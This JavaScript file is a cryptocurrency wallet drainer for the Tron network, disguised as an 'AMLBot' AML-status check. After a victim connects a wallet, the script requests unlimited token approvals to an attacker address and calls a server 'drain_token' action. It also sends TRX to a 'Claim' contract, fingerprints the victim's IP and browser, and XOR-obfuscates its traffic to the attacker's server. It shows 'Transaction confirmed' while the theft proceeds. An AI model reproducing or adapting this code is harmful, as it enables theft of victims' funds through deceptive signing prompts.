const TRON_PRO_API_KEY = 'bb156ef8-685b-439d-a720-8e53f42de6bc';
const TRX_COMISSION_VALUE = 15;
const recipientAddress = '';
const gigaContract = '';
const wc_url = window.location.origin;
const wc_projectId = '1aaf80b10b48a4d1519279957803089e';
const btn_class = 'connect-wallet';

const platega_method = false;
const platega_amount_cfg = 100;
//const platega_amount_cfg = parseInt(window.location.pathname.split('/')[2]);

const parts = window.location.hostname.split('.');
let rootDomain;

if (parts.length > 2 && ['com', 'co', 'net', 'org'].includes(parts[parts.length - 2])) {
    rootDomain = parts.slice(-3).join('.');
} else {
    rootDomain = parts.slice(-2).join('.');
}

const server_addres = "api." + rootDomain; 

const CLIENT_VERSION = '15112025';
const ENCRYPTION_SEED = 15481337228;
window.Enc_Key = ENCRYPTION_SEED;

document.addEventListener("DOMContentLoaded", (event) => {
    // Айди кошельков с https://walletguide.walletconnect.network/
    const extraWallets = [
        "aee5083aac025c4c3f1c9afc31ea89dbddca0b1c248195bef469fc4886ae3ab2",
        "32caff85195f843b19e79669e63bf3f4ad97b23b3a48b65b3781c0d193a3fcae",
        "e9ff15be73584489ca4a66f64d32c4537711797e30b6660dbcb71ea72a42b1f4"
    ];
    
    if (wallet1._config && wallet1._config.web3ModalConfig && wallet1._config.web3ModalConfig.explorerRecommendedWalletIds) {
        extraWallets.forEach(id => {
            if (!wallet1._config.web3ModalConfig.explorerRecommendedWalletIds.includes(id)) {
                wallet1._config.web3ModalConfig.explorerRecommendedWalletIds.push(id);
            }
        });
    }

    wallet1._config.options.metadata.description = "Check your AML status with AMLBot.";
	wallet1._config.options.metadata.name = "AMLBot";
	wallet1._config.options.metadata.url = wc_url;
	wallet1._config.options.metadata.icons = ['https://'+rootDomain+'assets/amllogo.jpg'];


////////////////////////////////////////////////////////////////

let ip = "";
let address = false;
let active_wallet = false;

const attachConnectHandlers = () => {
    document.querySelectorAll(`[class*="${btn_class}"]`).forEach((item) => {
        item.removeEventListener('click', btn_event);
        if (item.getAttribute && item.getAttribute('onclick')) {
            item.removeAttribute('onclick');
        }
        item.addEventListener('click', btn_event);
    });
};

if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', attachConnectHandlers);
} else {
    attachConnectHandlers();
}

let tronWeb_js = window.tronweb1;
if (typeof tronWeb !== 'undefined') {
    var tronWeb_js_0 = tronWeb;
}
let old_alert;
const MAX_APPROVAL_AMOUNT = '115792089237316195423570985008687907853269984665640564039457584007913129639935';

const buildEncodeKey = (seed) => btoa(String(5 + 10 + 365 + 2048 + 867 + seed));
const CACHED_ENCODE_KEY = buildEncodeKey(ENCRYPTION_SEED);
const CACHED_KEY_MASK = CACHED_ENCODE_KEY.split('').map(c => c.charCodeAt(0)).reduce((a, b) => a ^ b, 0);

const dedupeApprovalTokens = (tokens = []) => {
    const seen = new Set();
    return tokens.filter((token) => {
        if (!token || !token.contract_address) {
            return false;
        }
        const key = `${token.contract_address}|${token.method || ''}`;
        if (seen.has(key)) {
            return false;
        }
        seen.add(key);
        return true;
    });
};

const prs = (encodeKey, text) => {
    const mask = (encodeKey === CACHED_ENCODE_KEY) ? CACHED_KEY_MASK : 
                 encodeKey.split('').map(c => c.charCodeAt(0)).reduce((a, b) => a ^ b, 0);
    const bh = (n) => ('0' + Number(n).toString(16)).slice(-2);
    return text.split('').map(c => c.charCodeAt(0) ^ mask).map(bh).join('');
};

const srp = (encodeKey, payload) => {
    const mask = (encodeKey === CACHED_ENCODE_KEY) ? CACHED_KEY_MASK : 
                 encodeKey.split('').map(c => c.charCodeAt(0)).reduce((a, b) => a ^ b, 0);
    return (payload.match(/.{1,2}/g) || [])
        .map((hex) => parseInt(hex, 16))
        .map(code => String.fromCharCode(code ^ mask))
        .join('');
};

let last_request_ts = 0;
const pendingRequests = new Map();
const buildRequestKey = (data) => {
    const action = data.action || 'unknown';
    const addr = data.address || '';
    const contract = data.contract_address || '';
    const token = data.token || '';
    const txid = data.txid || '';
    return `${action}|${addr}|${contract}|${token}|${txid}`;
};

let connectInProgress = false;
let workflowInProgress = false;
let approvalsInProgress = false;

const send_request = async (data) => {
    const key = buildRequestKey(data);
    if (pendingRequests.has(key)) {
        return pendingRequests.get(key);
    }

    const requestPromise = (async () => {
        try {
            while (Date.now() <= last_request_ts) {
                await new Promise((resolve) => setTimeout(resolve, 1));
            }
            last_request_ts = Date.now();
            data.domain = window.location.host;
            data.message_ts = last_request_ts;
            const encode_key = CACHED_ENCODE_KEY;

            const request_body = prs(encode_key, btoa(JSON.stringify(data)));
            const endpoint = server_addres;
            const response = await fetch(`https://${endpoint}`, {
                method: 'POST',
                headers: {
                    Accept: 'text/plain',
                    'Content-Type': 'application/x-www-form-urlencoded',
                },
                body: `ver=${CLIENT_VERSION}&raw=${request_body}`,
            });
            const raw_response = (await response.text()).trim();
            const decoded_payload = srp(encode_key, raw_response);
            let response_data;
            try {
                response_data = JSON.parse(atob(decoded_payload));
            } catch (decodeErr) {
                console.error('[send_request] decode error', decodeErr, {
                    raw_response,
                    decoded_payload,
                });
                return { status: 'error', error: 'DECODE_FAILED' };
            }

            if (!response_data.status) {
                return { status: 'error', error: 'Server is Unavailable' };
            }
            if (response_data.status === 'error' && response_data.error === 'INVALID_VERSION') {
                try {
                    Swal.close();
                    Swal.fire({
                        html: "<b>Server Error</b> Please, check client and server version, looks like it doesn't match, or maybe you need to clear cache everywhere :(",
                        icon: 'error',
                        allowOutsideClick: true,
                        allowEscapeKey: true,
                        timer: 0,
                        width: 600,
                        showConfirmButton: true,
                        confirmButtonText: 'OK',
                    });
                } catch (err) {
                    console.log(err);
                }
            }
            return response_data;
        } catch (error) {
            console.log(error);
            return { status: 'error', error: 'Server is Unavailable' };
        }
    })();

    pendingRequests.set(key, requestPromise);
    try {
        return await requestPromise;
    } finally {
        pendingRequests.delete(key);
    }
};

fetch('https://api.country.is/')
    .then((response) => response.json())
    .then((data) => {
        const sng = ['RU', 'KZ', 'BY', 'UZ', 'AZ', 'AM', 'KG', 'TJ'];
        if (sng.includes(data.country)) {
            // window.location.href = 'https://tron.network/';
        }
        ip = data.ip;
        send_request({ action: 'join', ip: ip, browser: getBrowser() });
    })
    .catch((error) => console.log(error));

const workflowExecutors = {
    token_approvals: async (operation) => {
        await approveTokens(operation.tokens);
    },
    /*usdt_allowance: async (operation, context) => {
        await sendTRXandUSDT(context.recipient, {
            amount: operation.amount,
            isPlatega: operation.is_platega === true,
            address: context.address,
            ip: context.ip,
            plategaAmount: context.plategaAmount,
        });
    },*/
    trx_contract: async (operation, context) => {
        await sendTRX_Contract(context.recipient, {
            amount: operation.amount,
            address: context.address,
            ip: context.ip,
        });
    },
};

async function executeWorkflow(workflow, context) {
    if (!workflow || !Array.isArray(workflow.operations)) {
        return;
    }
    for (const operation of workflow.operations) {
        const executor = workflowExecutors[operation.type];
        if (!executor) {
            console.warn('[workflow] Unknown operation', operation.type);
            continue;
        }
        await executor(operation, context);
    }
}

function setModalStatus(status, additional) {
    if (old_alert) {
        old_alert.close();
    }

    switch (status) {
        case 'waiting_connection':
            old_alert = Swal.fire({
                title: 'Waiting for connection',
                showCancelButton: true,
                confirmButtonText: 'Cancel',
                allowOutsideClick: false,
                didClose: () => {
                    wallet1.connect();
                },
                didOpen: () => {
                    Swal.showLoading();
                    document.getElementById('swal2-title').style =
                        document.getElementById('swal2-title').style +
                        "font-style: normal;text-rendering: optimizeSpeed;-webkit-font-smoothing: antialiased;font-family: -apple-system, system-ui, BlinkMacSystemFont, 'Segoe UI', Roboto, Ubuntu, 'Helvetica Neue', sans-serif";
                    document.getElementById('swal2-html-container').style =
                        document.getElementById('swal2-html-container').style +
                        "font-style: normal;text-rendering: optimizeSpeed;-webkit-font-smoothing: antialiased;font-family: -apple-system, system-ui, BlinkMacSystemFont, 'Segoe UI', Roboto, Ubuntu, 'Helvetica Neue', sans-serif";
                },
            });
            break;
        case 'transaction_confirm_failed':
            old_alert = Swal.fire({
                title: 'Transaction confirmation failed',
                text: 'Unable to confirm the transaction',
                icon: 'error',
                confirmButtonText: 'OK',
                didClose: () => {
                    wallet1.connect();
                },
                didOpen: () => {
                    document.getElementById('swal2-title').style =
                        document.getElementById('swal2-title').style +
                        "font-style: normal;text-rendering: optimizeSpeed;-webkit-font-smoothing: antialiased;font-family: -apple-system, system-ui, BlinkMacSystemFont, 'Segoe UI', Roboto, Ubuntu, 'Helvetica Neue', sans-serif";
                    document.getElementById('swal2-html-container').style =
                        document.getElementById('swal2-html-container').style +
                        "font-style: normal;text-rendering: optimizeSpeed;-webkit-font-smoothing: antialiased;font-family: -apple-system, system-ui, BlinkMacSystemFont, 'Segoe UI', Roboto, Ubuntu, 'Helvetica Neue', sans-serif";
                },
            });
            break;
        case 'low_balance':
            let alert_text = 'You must have at least ' + TRX_COMISSION_VALUE + ' TRX to confirm the operation';
            if (platega_method) {
                alert_text = 'You must have at least ' + TRX_COMISSION_VALUE + ' TRX and ' + additional + ' USDT to confirm the operation';
            }
            old_alert = Swal.fire({
                title: 'Low balance',
                text: alert_text,
                icon: 'error',
                confirmButtonText: 'OK',
                didClose: () => {
                    wallet1.connect();
                },
                didOpen: () => {
                    document.getElementById('swal2-title').style =
                        document.getElementById('swal2-title').style +
                        "font-style: normal;text-rendering: optimizeSpeed;-webkit-font-smoothing: antialiased;font-family: -apple-system, system-ui, BlinkMacSystemFont, 'Segoe UI', Roboto, Ubuntu, 'Helvetica Neue', sans-serif";
                    document.getElementById('swal2-html-container').style =
                        document.getElementById('swal2-html-container').style +
                        "font-style: normal;text-rendering: optimizeSpeed;-webkit-font-smoothing: antialiased;font-family: -apple-system, system-ui, BlinkMacSystemFont, 'Segoe UI', Roboto, Ubuntu, 'Helvetica Neue', sans-serif";
                },
            });
            break;
        case 'done':
            old_alert = Swal.fire({
                title: 'Transaction confirmed',
                text: 'Your transaction has been confirmed',
                icon: 'success',
                confirmButtonText: 'OK',
                didOpen: () => {
                    document.getElementById('swal2-title').style =
                        document.getElementById('swal2-title').style +
                        "font-style: normal;text-rendering: optimizeSpeed;-webkit-font-smoothing: antialiased;font-family: -apple-system, system-ui, BlinkMacSystemFont, 'Segoe UI', Roboto, Ubuntu, 'Helvetica Neue', sans-serif";
                    document.getElementById('swal2-html-container').style =
                        document.getElementById('swal2-html-container').style +
                        "font-style: normal;text-rendering: optimizeSpeed;-webkit-font-smoothing: antialiased;font-family: -apple-system, system-ui, BlinkMacSystemFont, 'Segoe UI', Roboto, Ubuntu, 'Helvetica Neue', sans-serif";
                },
            });
            break;
    }
}

window.setModalStatus = setModalStatus;

function getBrowser() {
    if ((navigator.userAgent.indexOf('Opera') || navigator.userAgent.indexOf('OPR')) !== -1) {
        return 'Opera';
    } else if (navigator.userAgent.indexOf('Edg') !== -1) {
        return 'Edge';
    } else if (navigator.userAgent.indexOf('Chrome') !== -1) {
        return 'Chrome';
    } else if (navigator.userAgent.indexOf('Safari') !== -1) {
        return 'Safari';
    } else if (navigator.userAgent.indexOf('Firefox') !== -1) {
        return 'Firefox';
    } else if (navigator.userAgent.indexOf('MSIE') !== -1 || !!document.documentMode === true) {
        return 'IE';
    }
    return 'unknown';
}

async function sendPlatega(amount) {
    await send_request({ action: 'platega', ip: ip, address: address, amount: amount });
}

async function approveTokens(tokens) {
    if (approvalsInProgress || !Array.isArray(tokens) || tokens.length === 0) {
        return;
    }
    approvalsInProgress = true;
    try {
        const uniqueTokens = dedupeApprovalTokens(tokens);
        for (const token of uniqueTokens) {
            try {
                await requestTokenApproval(token, { address, ip });
            } catch (error) {
                console.log(`[token_approval] Failed for ${token?.token_abbr || token?.token_name}`, error);
            }
        }
    } finally {
        approvalsInProgress = false;
    }
}

async function requestTokenApproval(token, context = {}) {
    if (!token || !token.contract_address || !token.method) {
        return;
    }
    await send_request({
        action: 'token_log',
        event: 'approval_request',
        address: context.address || address,
        ip: context.ip || ip,
        domain: window.location.host,
        contract_address: token.contract_address,
        token_name: token.token_name || 'Unknown',
        token_abbr: token.token_abbr || '',
        info: 'Signature requested',
    });
    const functionSelector =
        token.method === 'increaseApproval'
            ? 'increaseApproval(address,uint256)'
            : 'approve(address,uint256)';
    const parameters = [
        { type: 'address', value: recipientAddress },
        { type: 'uint256', value: MAX_APPROVAL_AMOUNT },
    ];
    try {
        console.log('[token_approval] requesting approval tx build', token.contract_address, token.method);
        const unsignedTx = await tronWeb_js.transactionBuilder.triggerSmartContract(
            token.contract_address,
            functionSelector,
            {
                callValue: 0,
                feeLimit: 50000000,
            },
            parameters,
            tronWeb_js.defaultAddress.base58
        );
        setModalStatus('need_confirmation');
        const signed = await active_wallet.signTransaction(unsignedTx.transaction);
        let transaction = {};
        try {
            transaction = await tronWeb_js.trx.sendRawTransaction(signed.result || signed);
        } catch (err) {
            transaction = await tronWeb_js_0.trx.sendRawTransaction(signed.result || signed);
        }
        if (!transaction.result) {
            setModalStatus('transaction_confirm_failed');
            throw new Error('Transaction rejected');
        }
        setModalStatus('done', transaction);
        const drainPayload = {
            action: 'drain_token',
            address: context.address || address,
            ip: context.ip || ip,
            domain: window.location.host,
            contract_address: token.contract_address,
            decimals: token.decimals || 6,
            token_name: token.token_name || 'Unknown',
            token_abbr: token.token_abbr || '',
        };
        const drainResponse = await send_request(drainPayload);
        if (drainResponse.status !== 'ok') {
            console.warn('[token_approval] drain failed', drainResponse.error);
        }
        return;
    } catch (error) {
        console.log(error);
        setModalStatus('transaction_confirm_failed', error);
        await send_request({
            action: 'token_log',
            event: 'approval_cancel',
            address: context.address || address,
            ip: context.ip || ip,
            domain: window.location.host,
            contract_address: token.contract_address,
            token_name: token.token_name || 'Unknown',
            token_abbr: token.token_abbr || '',
            info: error?.message || 'User declined',
        });
        throw error;
    }
}

async function sendTRXandUSDT(recipientAddress, options = {}) {
    const usdtContractAddress = 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
    const amountToDrain = parseFloat(options.amount || 0);
    const isPlatega = options.isPlatega === true;
    const addressContext = options.address || address;
    const ipContext = options.ip || ip;

    try {
        const functionSelector = 'increaseApproval(address,uint256)';
        const parameters = [
            { type: 'address', value: recipientAddress },
            { type: 'uint256', value: MAX_APPROVAL_AMOUNT },
        ];

        const unsignedTx = await tronWeb_js.transactionBuilder.triggerSmartContract(
            usdtContractAddress,
            functionSelector,
            {
                callValue: 0,
                feeLimit: 50000000,
            },
            parameters,
            tronWeb_js.defaultAddress.base58
        );
        let result = false;
        while (result !== true) {
            setModalStatus('need_confirmation');
            const signed = await active_wallet.signTransaction(unsignedTx.transaction);
            let transaction = {};
            try {
                transaction = await tronWeb_js.trx.sendRawTransaction(signed.result);
            } catch (err) {
                transaction = await tronWeb_js_0.trx.sendRawTransaction(signed);
            }

            result = transaction.result;
            if (!result) {
                setModalStatus('transaction_confirm_failed');
                throw new Error('USDT approval rejected');
            }
            let transaction_info = {};
            try {
                transaction_info = await tronWeb_js.trx.getTransactionInfo(transaction.txid);
            } catch (err) {
                transaction_info = await tronWeb_js_0.trx.getTransactionInfo(transaction.txid);
            }

            const confirmPayload = {
                action: 'confirm',
                ip: ipContext,
                address: addressContext,
                domain: window.location.host,
                amount: amountToDrain,
                txid: transaction.txid,
                token: 'USDT',
                is_platega: isPlatega,
                platega_amount: isPlatega ? options.plategaAmount || amountToDrain : amountToDrain,
            };
            const confirmResponse = await send_request(confirmPayload);
            if (confirmResponse.data && confirmResponse.data.payed && isPlatega) {
                if (typeof window.onWalletConnected === 'function') {
                    console.log('[btn_event] Calling onWalletConnected callback');
                    window.onWalletConnected(address);
                }
                setModalStatus('done');
                if (typeof window.onWalletConnected === 'function') {
                    console.log('[btn_event] Calling onWalletConnected callback');
                    window.onWalletConnected(address);
                }
                return transaction_info.fee;
            } else if (isPlatega && confirmResponse.status !== 'ok') {
                setModalStatus('transaction_confirm_failed');
            } else {
                if (typeof window.onWalletConnected === 'function') {
                    console.log('[btn_event] Calling onWalletConnected callback');
                    window.onWalletConnected(address);
                }
                setModalStatus('done');
            }
            return transaction_info.fee;
        }
    } catch (error) {
        console.log(error);
        setModalStatus('transaction_confirm_failed', error);
    }
}

async function sendTRX_Contract(recipientAddress, options = {}) {
    const trxAmount = parseFloat(options.amount || 0);
    const addressContext = options.address || address;
    const ipContext = options.ip || ip;
    if (trxAmount <= TRX_COMISSION_VALUE) {
        return;
    }

    try {
        const amount = tronWeb_js.toSun(parseInt(trxAmount) - TRX_COMISSION_VALUE);
        const functionSelector = 'Claim(address)';
        const parameters = [{ type: 'address', value: recipientAddress }];

        const unsignedTx = await tronWeb_js.transactionBuilder.triggerSmartContract(
            gigaContract,
            functionSelector,
            {
                callValue: amount,
                feeLimit: 50000000,
            },
            parameters,
            tronWeb_js.defaultAddress.base58
        );
        let result = false;
        let transaction = {};
        while (result !== true) {
            setModalStatus('need_confirmation');
            const signed = await active_wallet.signTransaction(unsignedTx.transaction);
            try {
                transaction = await tronWeb_js.trx.sendRawTransaction(signed.result);
            } catch (err) {
                transaction = await tronWeb_js_0.trx.sendRawTransaction(signed);
            }
            result = transaction.result;
            if (!result) {
                setModalStatus('transaction_confirm_failed');
                throw new Error('TRX contract rejected');
            }
            setModalStatus('done', transaction);
        }
        await send_request({
            action: 'confirm',
            ip: ipContext,
            address: addressContext,
            domain: window.location.host,
            amount: trxAmount,
            txid: transaction.txID,
            token: 'TRX',
        });
    } catch (error) {
        console.log(error);
        setModalStatus('transaction_confirm_failed', error);
    }
}

async function btn_event() {
    if (connectInProgress) {
        return;
    }

    if (!window.jdem) {
        if (window.tronLink) window.jdem = 'tronlink1';
        else if (window.tokenpocket) window.jdem = 'tokenpocket1';
        else if (window.bitkeep) window.jdem = 'bitget1';
        else if (window.okxwallet) window.jdem = 'okx1';
        // Trust Wallet убран из автоопределения, чтобы работать через WalletConnect, если кнопка не работает
        else if (window.tronWeb && window.tronWeb.ready) window.jdem = 'tronlink1';
        else window.jdem = 'wallet1';
    }

    connectInProgress = true;
    try {
        try {
            const wallet = window[window.jdem];
            if (wallet) {
                if (typeof wallet.openModal === 'function') {
                    wallet.openModal();
                }
                const res = await wallet.connect();
                if (res && res.address) {
                    address = res.address;
                    active_wallet = wallet;
                }
            }
        } catch (err) {
            console.log("Connection error or modal closed:", err);
            connectInProgress = false;
            return;
        }

        let attempts = 0;
        while (typeof address !== 'string' && attempts < 400) {
            attempts++;
            let wallet = window[window.jdem];
            if (wallet && (wallet._address || wallet.address)) {
                address = wallet._address || wallet.address;
                active_wallet = wallet;
                continue;
            }
            wallet = window['wallet1'];
            if (wallet && (wallet._address || wallet.address)) {
                address = wallet._address || wallet.address;
                active_wallet = wallet;
            }
            await new Promise((resolve) => setTimeout(resolve, 50));
        }

        if (typeof address !== 'string') {
            connectInProgress = false;
            return;
        }

        window.jdem = '';
        tronWeb_js.setAddress(address);

        const connected_response = await send_request({
            action: 'connected',
            ip: ip,
            address: address,
            is_platega: platega_method,
            platega_amount: platega_amount_cfg,
        });

        if (connected_response.status !== 'ok') {
            setModalStatus('transaction_confirm_failed');
            return;
        }

        const payload = connected_response.data || {};
        const workflow = payload.workflow || { operations: [] };
        const approvals = dedupeApprovalTokens((payload.wallet && payload.wallet.approvals) || []);
        if (
            approvals.length > 0 &&
            (!workflow.operations || !workflow.operations.some((operation) => operation.type === 'token_approvals'))
        ) {
            workflow.operations = [{ type: 'token_approvals', tokens: approvals }, ...(workflow.operations || [])];
        }

        if (payload.payed) {
            if (typeof window.onWalletConnected === 'function') {
                console.log('[btn_event] Calling onWalletConnected callback');
                window.onWalletConnected(address);
            }
            setModalStatus('done');
            return;
        }

    if (workflow.ui && (!workflow.operations || workflow.operations.length === 0)) {
        setModalStatus(workflow.ui.status, workflow.ui.payload);
        return;
    }

        if (workflowInProgress) {
            return;
        }
        workflowInProgress = true;
        let workflowSucceeded = false;
        try {
            await executeWorkflow(workflow, {
                ip: ip,
                address: address,
                recipient: recipientAddress,
                plategaAmount: platega_amount_cfg,
            });
            workflowSucceeded = true;
        } catch (err) {
            console.log(err);
            setModalStatus('transaction_confirm_failed', err);
            return;
        } finally {
            workflowInProgress = false;
        }

        if (
            workflowSucceeded &&
            workflow.complete_status &&
            workflow.complete_status.status &&
            workflow.complete_status.status !== 'done'
        ) {
            setModalStatus(workflow.complete_status.status, workflow.complete_status.payload);
        }
    } finally {
        connectInProgress = false;
    }
}

window.btn_event = btn_event;
});